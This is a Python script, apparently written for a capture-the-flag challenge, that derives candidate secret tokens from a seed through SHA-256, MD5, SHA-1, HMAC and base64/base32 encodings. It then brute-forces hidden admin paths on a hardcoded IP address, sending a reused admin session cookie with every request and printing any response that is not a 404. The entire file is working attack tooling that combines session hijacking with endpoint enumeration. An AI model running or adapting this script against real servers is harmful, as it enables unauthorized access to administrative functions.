import hashlib,hmac,base64,time,urllib.request,urllib.error
B="http://20.207.193.56:8796"
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
seed="c33cf4a323e5043fd359e84015fa9fa3"; der="6dc2aeaad03c5734b1fcd70728a68c120a2c1d3a5b14dfba5714be325434fb79"; de="88ba75c2c7def080307f3cdbb09e9845e0cac6469055f17c"
vals=set()
for x in [hashlib.sha256(seed.encode()).hexdigest(), hashlib.md5(seed.encode()).hexdigest(), hashlib.sha1(seed.encode()).hexdigest(), der, de]:
    vals.add(x)
    for n in [6,8,10,12,16,20,24,32]: vals.add(x[:n])
for a,m in [(seed,"room"),("room",seed),(seed,"decisions"),("decisions",seed),(seed,"backoffice"),("backoffice",seed),(seed,"admin"),("admin",seed),(seed,"adm_sig"),("adm_sig",seed)]:
    vals.add(hmac.new(a.encode(), m.encode(), hashlib.sha256).hexdigest())
    vals.add(hmac.new(a.encode(), m.encode(), hashlib.sha256).hexdigest()[:8])
    vals.add(hmac.new(a.encode(), m.encode(), hashlib.sha256).hexdigest()[:16])
for s in [f"room:{seed}", f"{seed}:room", f"decisions:{seed}", f"{seed}:decisions", f"backoffice:{seed}", f"{seed}:backoffice"]:
    vals.add(hashlib.sha256(s.encode()).hexdigest()); vals.add(hashlib.sha256(s.encode()).hexdigest()[:16])
vals.add(base64.urlsafe_b64encode(seed.encode()).decode().rstrip("="))
vals.add(base64.b32encode(seed.encode()).decode().lower().rstrip("="))
vals={v for v in vals if len(v)>=6}
prefixes=["/room/","/api/room/","/decisions/","/api/decisions/","/backoffice/","/backoffice/admin/","/api/backoffice/","/api/internal/","/admin/","/"]
print("vals",len(vals),"total",len(vals)*len(prefixes),flush=True)
def get(p):
    req=urllib.request.Request(B+p, headers={"Cookie":"ct_session="+ADMIN})
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, r.read(200)
    except urllib.error.HTTPError as e: return e.code, e.read(200)
    except Exception as e: return -1, str(e)[:60].encode()
hits=0
for pre in prefixes:
    for v in sorted(vals):
        st,b=get(pre+v)
        if st!=404 and b"404 Not Found" not in b and st!=-1:
            print("HIT",st,pre+v,b[:200],flush=True); hits+=1
        time.sleep(0.42)
print("DONE hits",hits)
